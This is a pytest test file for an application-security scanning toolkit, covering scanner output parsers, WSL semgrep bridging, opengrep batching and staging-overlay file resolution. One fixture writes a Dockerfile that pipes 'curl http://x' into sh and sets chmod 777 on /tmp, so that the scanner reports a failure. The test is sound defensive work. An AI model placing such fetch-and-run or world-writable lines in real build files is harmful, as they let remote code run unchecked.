# -*- coding: utf-8 -*-
"""Zero-Mock branch coverage tests for AppSec parsers, external runners, opengrep, and overlay."""

from __future__ import annotations

import json
import os
import subprocess
import sys
from pathlib import Path
from types import SimpleNamespace
from typing import Any, List

import pytest

HUB_ROOT = next(
    p for p in Path(__file__).resolve().parents if (p / "scripts" / "_internal").is_dir()
)
if str(HUB_ROOT / "scripts") not in sys.path:
    sys.path.insert(0, str(HUB_ROOT / "scripts"))

from _internal.ast_guard_validator.appsec_engine import (
    _collect_ext_scanner_findings,
    _resolve_appsec_unverified_reason,
    run_appsec_scan,
    scan_appsec_directory,
)
from _internal.ast_guard_validator.appsec_scanner_parsers import (
    _extract_scanner_findings,
    _parse_single_scanner_result,
    _resolve_bandit_targets,
    _resolve_python_manifest,
    _resolve_python_tool_bin,
    _scanner_cmd,
    _score_parsed_scanner_payload,
    _user_scripts_fallback_dirs,
)
from _internal.ast_guard_validator.npm_audit_runner import _OFFLINE_ERR_TOKENS
from _internal.ast_guard_validator.external_appsec_runners import (
    _decode_wsl_bytes,
    _decode_wsl_list_output,
    _exec_external_scanner_cmd,
    _exec_wsl_semgrep,
    _maybe_run_semgrep_wsl,
    _missing_scanner_result,
    _prepare_external_scanner,
    _resolve_tool_missing_reason,
    _should_use_nk_gitleaks_cfg,
    has_installed_wsl_distro,
    run_external_appsec_scanners,
)
from _internal.ast_guard_validator.opengrep_runner import (
    _batch_opengrep_targets,
    _coerce_stream_text,
    _normalize_opengrep_findings,
    _parse_opengrep_output,
    _resolve_opengrep_rules,
    run_opengrep_scan,
)
from _internal.ast_guard_validator.overlay_scan_resolver import (
    is_deleted_rel_path,
    load_deleted_manifest_set,
    resolve_overlay_roots,
    resolve_overlay_scan_files,
)

pytestmark = pytest.mark.fast


def test_appsec_parsers_bin_targets_manifests_and_cmds(tmp_path: Path) -> None:
    assert len(_user_scripts_fallback_dirs()) >= 1
    assert _resolve_python_tool_bin("bandit", which_fn=lambda _: "/bin/bandit") == "/bin/bandit"
    assert _resolve_python_tool_bin("unknown_tool", which_fn=lambda _: None) is None
    assert _resolve_python_tool_bin("bandit", which_fn=lambda _: None, env={"PATH": ""}) is None

    fb_dir = tmp_path / "scripts_bin"
    fb_dir.mkdir()
    exe_name = "bandit.exe" if os.name == "nt" else "bandit"
    fake_bin = fb_dir / exe_name
    fake_bin.write_text("stub", encoding="utf-8")
    resolved = _resolve_python_tool_bin(
        "bandit", which_fn=lambda _: None, env={"PATH": str(tmp_path)}, fallback_dirs=[fb_dir]
    )
    assert resolved == str(fake_bin)
    assert (
        _resolve_python_tool_bin(
            "mypy", which_fn=lambda _: None, env={"PATH": str(tmp_path)}, fallback_dirs=[fb_dir]
        )
        is None
    )

    assert _resolve_bandit_targets(None) == ["."]
    proj = tmp_path / "proj"
    proj.mkdir()
    assert _resolve_bandit_targets(proj) == ["."]
    (proj / "src").mkdir()
    assert _resolve_bandit_targets(proj) == ["src"]
    assert _resolve_python_manifest(proj) is None
    (proj / "backend").mkdir()
    (proj / "backend" / "pyproject.toml").write_text("[project]\n", encoding="utf-8")
    assert _resolve_python_manifest(proj) == ("proj", proj / "backend")
    req_f = proj / "requirements.txt"
    req_f.write_text("pytest\n", encoding="utf-8")
    assert _resolve_python_manifest(proj) == ("req", req_f)


def test_appsec_parsers_cmds_extractors_and_scoring(tmp_path: Path) -> None:
    req = tmp_path / "requirements.txt"
    cfg = tmp_path / "gl.toml"
    assert "-r" in _scanner_cmd("bandit", "/b", tmp_path)
    assert "--config" in _scanner_cmd("semgrep", "/s")
    assert str(cfg) in _scanner_cmd("gitleaks", "/g", gitleaks_cfg=cfg)
    assert "--config" not in _scanner_cmd("gitleaks", "/g")
    assert _scanner_cmd("pip-audit", "/p", py_manifest=None) == ["/p", "--format", "json"]
    assert "-r" in _scanner_cmd("pip-audit", "/p", py_manifest=("req", req))
    assert str(tmp_path) in _scanner_cmd("pip-audit", "/p", py_manifest=("proj", tmp_path))

    b_json = {"results": [{"test_id": "B105", "filename": "a.py", "line_number": 4}, "skip"]}
    s_json = {"results": [{"check_id": "R1", "path": "a.py", "start": {"line": 2}, "extra": {}}]}
    g_json = [{"RuleID": "aws", "File": "k.py", "StartLine": 1, "Description": "key"}]
    p_json = {"dependencies": [{"name": "pkg", "vulns": [{"id": "CVE-1", "description": "bad"}]}]}
    assert _extract_scanner_findings("bandit", b_json)[0]["rule_id"] == "B105"
    assert _extract_scanner_findings("semgrep", s_json)[0]["line"] == 2
    assert _extract_scanner_findings("gitleaks", g_json)[0]["rule_id"] == "aws"
    assert _extract_scanner_findings("pip-audit", p_json)[0]["rule_id"] == "CVE-1"
    assert _extract_scanner_findings("unknown", {}) == []


def test_appsec_parsers_parse_single_result_branches() -> None:
    assert _extract_scanner_findings("bandit", "not_dict") == []
    assert _extract_scanner_findings("semgrep", "not_dict") == []
    assert _extract_scanner_findings("gitleaks", "not_list") == []
    assert _extract_scanner_findings("pip-audit", "not_dict") == []

    assert _score_parsed_scanner_payload("gitleaks", 0, {"results": []}) == (0, True, None)
    assert _score_parsed_scanner_payload("gitleaks", 1, {"results": []}) == (
        0,
        None,
        "exit_1_empty",
    )
    assert _score_parsed_scanner_payload("pip-audit", 0, {"dependencies": []}) == (0, True, None)
    assert _score_parsed_scanner_payload("unknown", 0, {})[2] == "invalid_or_empty_json"

    offline = _parse_single_scanner_result("pip-audit", 1, "", _OFFLINE_ERR_TOKENS[0])
    assert offline["status"] == "UNVERIFIED"
    assert offline["reason"] == "pip-audit_offline"
    bad_json = _parse_single_scanner_result("bandit", 1, "{bad", "")
    assert bad_json["reason"] == "invalid_or_empty_json"
    fail_res = _parse_single_scanner_result(
        "bandit", 1, json.dumps({"results": [{"test_id": "B301"}]}), ""
    )
    assert fail_res["status"] == "FAIL"
    assert len(fail_res["findings"]) == 1


def test_external_appsec_wsl_decoders_and_semgrep_bridge(tmp_path: Path) -> None:
    assert _decode_wsl_bytes("ok") == "ok"
    assert _decode_wsl_bytes("bad\x00x") is None
    assert _decode_wsl_bytes(b"utf8") == "utf8"
    assert _decode_wsl_bytes(b"a\x00b") is None
    assert _decode_wsl_list_output("Ubuntu\x00\n") == "Ubuntu\n"
    assert _decode_wsl_list_output("Ubuntu\n".encode("utf-16-le")) == "Ubuntu\n"
    assert _decode_wsl_list_output(123) == ""

    assert has_installed_wsl_distro(
        "wsl.exe", run_fn=lambda *a, **k: SimpleNamespace(returncode=0, stdout=b"Ubuntu\n")
    )
    assert not has_installed_wsl_distro(
        "wsl.exe", run_fn=lambda *a, **k: SimpleNamespace(returncode=1, stdout=b"")
    )
    assert not has_installed_wsl_distro(
        "wsl.exe", run_fn=lambda *a, **k: (_ for _ in ()).throw(OSError("no wsl"))
    )

    seq = iter(
        [
            SimpleNamespace(returncode=0, stdout=b"/usr/local/bin/semgrep\n", stderr=b""),
            SimpleNamespace(returncode=0, stdout=b'{"results": []}', stderr=b""),
        ]
    )
    wsl_ok = _exec_wsl_semgrep("wsl.exe", tmp_path, 10.0, run_sub_fn=lambda *a, **k: next(seq))
    assert wsl_ok["status"] == "PASS"

    wsl_miss = _exec_wsl_semgrep(
        "wsl.exe",
        tmp_path,
        10.0,
        run_sub_fn=lambda *a, **k: SimpleNamespace(returncode=1, stdout=b""),
    )
    assert wsl_miss["reason"] == "UNSUPPORTED_OS_WINDOWS"


def test_external_appsec_wsl_errors_gitleaks_cfg_and_orchestrator(tmp_path: Path) -> None:
    bad_wsl = _maybe_run_semgrep_wsl(
        tmp_path,
        5.0,
        which_fn=lambda _: "wsl.exe",
        has_distro_fn=lambda *a, **k: True,
        run_sub_fn=lambda *a, **k: (_ for _ in ()).throw(OSError("boom")),
    )
    assert bad_wsl["reason"] == "UNSUPPORTED_OS_WINDOWS"
    assert _missing_scanner_result("bandit", tmp_path, 5.0, os_name="posix")["reason"] == (
        "binary_missing"
    )

    proj = tmp_path / "hub_proj"
    (proj / "nk_tracking").mkdir(parents=True)
    assert _should_use_nk_gitleaks_cfg("gitleaks", proj, None) is True
    assert _should_use_nk_gitleaks_cfg("bandit", proj, None) is False

    seen_cmds: List[List[str]] = []

    def _capture_run(cmd: List[str], *, cwd: Path, env: dict[str, str], timeout_sec: float) -> Any:
        _ = cwd, env, timeout_sec
        seen_cmds.append(cmd)
        return SimpleNamespace(returncode=0, stdout="[]", stderr="")

    _exec_external_scanner_cmd("gitleaks", "/gl", proj, _capture_run, 5.0, None, True)
    assert "--config" in seen_cmds[0]

    _, _, _, early_skip = _prepare_external_scanner(
        "pip-audit", proj, None, 5.0, which_fn=lambda _: "/p"
    )
    assert early_skip is not None
    assert early_skip["status"] == "SKIPPED"
    assert (
        _resolve_tool_missing_reason(
            {"semgrep": {"status": "TOOL_MISSING", "reason": "UNSUPPORTED_OS_WINDOWS"}}, ["semgrep"]
        )
        == "UNSUPPORTED_OS_WINDOWS"
    )


def test_external_appsec_run_all_and_error_handling(tmp_path: Path) -> None:
    miss = run_external_appsec_scanners(tmp_path / "nonexistent")
    assert miss["status"] == "UNVERIFIED"

    proj = tmp_path / "app"
    proj.mkdir()

    def _ok_sub(cmd: List[str], *, cwd: Path, env: dict[str, str], timeout_sec: float) -> Any:
        _ = cwd, env, timeout_sec
        exe = str(cmd[0])
        if "gitleaks" in exe:
            return SimpleNamespace(returncode=0, stdout="[]", stderr="")
        if "pip-audit" in exe:
            return SimpleNamespace(returncode=0, stdout='{"dependencies": []}', stderr="")
        return SimpleNamespace(returncode=0, stdout='{"results": []}', stderr="")

    ok_res = run_external_appsec_scanners(
        proj, run_sub_fn=_ok_sub, which_fn=lambda t: f"/bin/{t}", os_name="posix"
    )
    assert ok_res["status"] == "PASS"

    def _timeout_sub(cmd: List[str], *, cwd: Path, env: dict[str, str], timeout_sec: float) -> Any:
        _ = cwd, env
        raise subprocess.TimeoutExpired(cmd=cmd, timeout=timeout_sec)

    to_res = run_external_appsec_scanners(
        proj, run_sub_fn=_timeout_sub, which_fn=lambda t: f"/bin/{t}", os_name="posix"
    )
    assert to_res["status"] == "UNVERIFIED"
    assert to_res["tools"]["bandit"]["reason"] == "TimeoutExpired"


def test_opengrep_runner_parsing_and_batching(tmp_path: Path) -> None:
    assert _coerce_stream_text(b"abc") == "abc"
    assert _coerce_stream_text(None) == ""
    assert _parse_opengrep_output(2, "")["reason"] == "exit_2"
    assert _parse_opengrep_output(0, "not-json")["reason"] == "parse_error"
    assert _parse_opengrep_output(0, '{"results": [], "errors": ["e"]}')["reason"] == (
        "opengrep_errors"
    )
    assert _parse_opengrep_output(1, '{"results": []}')["reason"] == "exit_1_empty"
    assert _normalize_opengrep_findings(["skip", {"check_id": "r", "path": "a.py"}])[0]["line"] == 0

    batches = _batch_opengrep_targets(["og"], [f"f_{i}_{'x' * 500}.py" for i in range(60)])
    assert len(batches) >= 2
    rules = tmp_path / "rules.yml"
    rules.write_text("rules: []\n", encoding="utf-8")
    assert _resolve_opengrep_rules(tmp_path, rules) == rules
    assert _resolve_opengrep_rules(tmp_path, tmp_path / "missing.yml") is None


def test_opengrep_runner_scan_di_branches(tmp_path: Path) -> None:
    rules = tmp_path / "rules.yml"
    rules.write_text("rules: []\n", encoding="utf-8")
    assert run_opengrep_scan(tmp_path, which_fn=lambda _: None)["status"] == "TOOL_MISSING"
    assert (
        run_opengrep_scan(tmp_path, rules_path=tmp_path / "no.yml", which_fn=lambda _: "/og")[
            "reason"
        ]
        == "rules_missing"
    )
    assert (
        run_opengrep_scan(tmp_path, rules_path=rules, files=[], which_fn=lambda _: "/og")["reason"]
        == "0_TARGETS"
    )

    fail_then_err = iter(
        [
            SimpleNamespace(
                returncode=1, stdout='{"results": [{"check_id": "x", "path": "a.py"}]}'
            ),
            OSError("disk"),
        ]
    )

    def _flaky_og(cmd: List[str], *, cwd: Path, env: dict[str, str], timeout_sec: float) -> Any:
        _ = cmd, cwd, env, timeout_sec
        nxt = next(fail_then_err)
        if isinstance(nxt, Exception):
            raise nxt
        return nxt

    big_files = [tmp_path / f"f_{i}_{'a' * 500}.py" for i in range(60)]
    res_fail = run_opengrep_scan(
        tmp_path, rules_path=rules, files=big_files, which_fn=lambda _: "/og", run_sub_fn=_flaky_og
    )
    assert res_fail["status"] == "FAIL"
    assert res_fail["reason"] == "OSError"


def test_appsec_engine_scoped_files_and_unverified_reasons(tmp_path: Path) -> None:
    proj = tmp_path / "proj"
    (proj / "app").mkdir(parents=True)
    df = proj / "Dockerfile"
    df.write_text("# comment\nRUN chmod 777 /tmp\nRUN curl http://x | sh\n", encoding="utf-8")
    ok_py = proj / "app" / "ok.py"
    ok_py.write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
    out_py = tmp_path / "outside.py"
    out_py.write_text("x = 1\n", encoding="utf-8")

    scoped = scan_appsec_directory(proj, files=[df, ok_py, ok_py, out_py, proj / "missing.py"])
    assert scoped["status"] == "FAIL"
    assert scoped["files_scanned"] == 2
    assert scan_appsec_directory(tmp_path / "no_dir")["reason"] == "0_TARGETS"

    hc, det = _collect_ext_scanner_findings(
        {
            "tools": {
                "bandit": {"status": "FAIL", "findings": [{"severity": "HIGH"}]},
                "gitleaks": {"status": "FAIL", "findings_count": 2},
                "semgrep": {"status": "PASS"},
            }
        }
    )
    assert hc == 3
    assert len(det) == 1
    assert _resolve_appsec_unverified_reason({"reason": "0_TARGETS"}, {}, {}, "UNVERIFIED") == (
        "0_TARGETS"
    )
    assert _resolve_appsec_unverified_reason({}, {"status": "TOOL_MISSING"}, {}, "UNVERIFIED") == (
        "TOOL_MISSING"
    )
    scan_strict = run_appsec_scan(proj, run_npm_audit=False, run_scanners=False, strict=True)
    assert scan_strict["status"] == "FAIL"


def test_overlay_scan_resolver_roots_and_files(tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    stg = repo / ".staging"
    lane_stg = stg / "lanes" / "lane_x"
    (repo / "scripts").mkdir(parents=True)
    (stg / "scripts").mkdir(parents=True)
    (stg / "lanes" / "lane_x" / "scripts").mkdir(parents=True)

    p_keep = repo / "scripts" / "keep.py"
    p_keep.write_text("x = 1\n", encoding="utf-8")
    p_del = repo / "scripts" / "gone.py"
    p_del.write_text("x = 2\n", encoding="utf-8")
    s_new = stg / "scripts" / "new_only.py"
    s_new.write_text("x = 3\n", encoding="utf-8")
    (lane_stg / "scripts" / "lane_f.py").write_text("x = 4\n", encoding="utf-8")
    (stg / ".deleted_files.json").write_text(json.dumps(["scripts/gone.py"]), encoding="utf-8")

    assert is_deleted_rel_path("scripts/gone.py", {"scripts/gone.py"})
    assert is_deleted_rel_path("scripts/dir/a.py", {"scripts/dir"})
    assert load_deleted_manifest_set(stg) == {"scripts/gone.py"}

    ns_none = SimpleNamespace(stage_dir=None, lane_id=None)
    assert resolve_overlay_roots(ns_none, repo, [("all", False)]) == (repo.resolve(), stg.resolve())
    assert resolve_overlay_roots(ns_none, tmp_path, [(str(p_keep), False)])[0] == repo.resolve()
    ns_lane = SimpleNamespace(stage_dir=None, lane_id="lane_x")
    assert resolve_overlay_roots(ns_lane, tmp_path, [(str(lane_stg / "scripts"), False)])[0] == (
        repo.resolve()
    )

    py_files, _tgts, _pr, _sr, _del, err = resolve_overlay_scan_files(
        [("all", False)], ns_none, repo
    )
    assert err is None
    assert p_del not in py_files
    assert s_new in py_files

    py_miss, _, _, _, _, err_miss = resolve_overlay_scan_files(
        [(str(repo / "scripts" / "new_only.py"), False)], ns_none, repo
    )
    assert err_miss is None
    assert py_miss == [s_new]


def test_overlay_scan_resolver_error_branches(tmp_path: Path) -> None:
    empty_repo = tmp_path / "empty_repo"
    empty_repo.mkdir()
    ns = SimpleNamespace(stage_dir=None, lane_id=None)

    _, _, _, _, _, err_no_roots = resolve_overlay_scan_files([("all", False)], ns, empty_repo)
    assert err_no_roots is not None
    assert "NO_SCAN_ROOTS" in err_no_roots

    _, _, _, _, _, err_blank = resolve_overlay_scan_files([("   ", False)], ns, empty_repo)
    assert err_blank is not None
    assert "Empty" in err_blank

    f_not_dir = empty_repo / "file.py"
    f_not_dir.write_text("x = 1\n", encoding="utf-8")
    _, _, _, _, _, err_req_miss = resolve_overlay_scan_files(
        [(str(empty_repo / "no_stg"), True)], ns, empty_repo
    )
    assert err_req_miss is not None
    _, _, _, _, _, err_req_file = resolve_overlay_scan_files(
        [(str(f_not_dir), True)], ns, empty_repo
    )
    assert err_req_file is not None
    assert "not a directory" in err_req_file

    _, _, _, _, _, err_outside = resolve_overlay_scan_files(
        [(str(tmp_path / "absent.py"), False)], ns, empty_repo
    )
    assert err_outside is not None
    stg = empty_repo / ".staging"
    stg.mkdir()
    (stg / ".deleted_files.json").write_text("{corrupt", encoding="utf-8")
    _, _, _, _, _, err_bad_man = resolve_overlay_scan_files([("all", False)], ns, empty_repo)
    assert err_bad_man is not None


def test_overlay_scan_resolver_stage_dir_and_subpath_targets(tmp_path: Path) -> None:
    repo = tmp_path / "repo_ov"
    stg = repo / ".staging"
    (repo / "scripts").mkdir(parents=True)
    (stg / "scripts").mkdir(parents=True)
    (repo / "scripts" / "base.py").write_text("A = 1\n", encoding="utf-8")
    (stg / "scripts" / "base.py").write_text("A = 2\n", encoding="utf-8")
    outside = tmp_path / "ext_dir"
    outside.mkdir()
    (outside / "ext.py").write_text("B = 1\n", encoding="utf-8")

    ns_stg = SimpleNamespace(stage_dir=str(stg), lane_id=None)
    py_stg, _, _, _, _, err_stg = resolve_overlay_scan_files([(str(stg), True)], ns_stg, repo)
    assert err_stg is None
    assert (stg / "scripts" / "base.py") in py_stg

    py_sub, _, _, _, _, err_sub = resolve_overlay_scan_files(
        [(str(stg / "scripts"), False), (str(outside), False)], ns_stg, repo
    )
    assert err_sub is None
    assert (outside / "ext.py") in py_sub

    py_root_stg, _, _, _, _, err_rs = resolve_overlay_scan_files([(str(stg), False)], ns_stg, repo)
    assert err_rs is None
    assert (stg / "scripts" / "base.py") in py_root_stg
